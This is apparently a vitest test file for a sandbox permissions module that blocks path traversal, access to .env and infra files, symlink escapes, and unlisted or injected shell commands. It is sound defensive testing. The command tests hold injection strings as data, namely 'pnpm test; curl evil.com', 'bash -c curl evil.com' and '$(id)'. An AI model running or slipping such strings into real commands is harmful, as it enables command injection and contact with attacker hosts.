import { describe, expect, it } from 'vitest';
import { assertCommandAllowed, globMatch, resolveSafePath } from './permissions.js';

const allow = ['src/', 'test/'];
const deny = ['.github/', 'infra/', '**/*.env*', '**/*test*'];

function realpath(map: Record<string, string>) {
  return (candidate: string) => {
    if (candidate in map) {
      const target = map[candidate];
      if (target === undefined) throw new Error('missing');
      return target;
    }
    if (candidate.startsWith('/repo')) return candidate;
    throw new Error('missing');
  };
}

describe('path permissions', () => {
  const base = {
    root: '/repo',
    allow,
    deny,
    realpath: realpath({ '/repo': '/repo' }),
  };

  it('matches globs for directories, stars, and env files', () => {
    expect(globMatch('src/', 'src/app.ts')).toBe(true);
    expect(globMatch('**/*.env*', '.env')).toBe(true);
    expect(globMatch('**/*.env*', 'config/.env.local')).toBe(true);
    expect(globMatch('**/*test*', 'src/app.test.ts')).toBe(true);
  });

  it('allows a normal source file and rejects traversal, denial, and symlink escape', () => {
    expect(resolveSafePath({ ...base, requested: 'src/app.ts' })).toBe('/repo/src/app.ts');
    expect(() => resolveSafePath({ ...base, requested: '../etc/passwd' })).toThrow(/escapes/);
    expect(() => resolveSafePath({ ...base, requested: '/etc/passwd' })).toThrow(/escapes/);
    expect(() => resolveSafePath({ ...base, requested: 'src/../../etc/passwd' })).toThrow(
      /escapes/,
    );
    expect(() => resolveSafePath({ ...base, requested: '.env' })).toThrow(/denied/);
    expect(() => resolveSafePath({ ...base, requested: 'infra/main.tf' })).toThrow(/denied/);
    expect(() => resolveSafePath({ ...base, requested: 'src/app.test.ts' })).toThrow(/denied/);
    expect(() => resolveSafePath({ ...base, requested: 'docs/readme.md' })).toThrow(/not allowed/);
    expect(() =>
      resolveSafePath({
        ...base,
        requested: 'src/link',
        realpath: realpath({ '/repo': '/repo', '/repo/src/link': '/etc/passwd' }),
      }),
    ).toThrow(/symlink/);
  });
});

describe('command permissions', () => {
  const rules = [
    { program: 'pnpm', args: [{ kind: 'exact' as const, value: 'test' }] },
    { program: 'git', args: [{ kind: 'exact' as const, value: 'diff' }] },
    {
      program: 'pnpm',
      args: [{ kind: 'exact' as const, value: 'exec' }, { kind: 'any' as const }],
    },
  ];

  it('allows an exact command and rejects injection, paths, and substring tricks', () => {
    expect(() => assertCommandAllowed(['pnpm', 'test'], rules)).not.toThrow();
    expect(() => assertCommandAllowed(['pnpm', 'exec', 'vitest'], rules)).not.toThrow();
    expect(() => assertCommandAllowed(['pnpm', 'test; curl evil.com'], rules)).toThrow(
      /metacharacter/,
    );
    expect(() => assertCommandAllowed(['bash', '-c', 'curl evil.com'], rules)).toThrow(
      /not allowed/,
    );
    expect(() => assertCommandAllowed(['pnpmtest'], rules)).toThrow(/not allowed/);
    expect(() => assertCommandAllowed(['pnpm', 'install'], rules)).toThrow(/not allowed/);
    expect(() => assertCommandAllowed(['/usr/bin/pnpm', 'test'], rules)).toThrow(/not allowed/);
    expect(() => assertCommandAllowed(['git', 'diff', '--', '$(id)'], rules)).toThrow(
      /metacharacter|not allowed/,
    );
  });
});
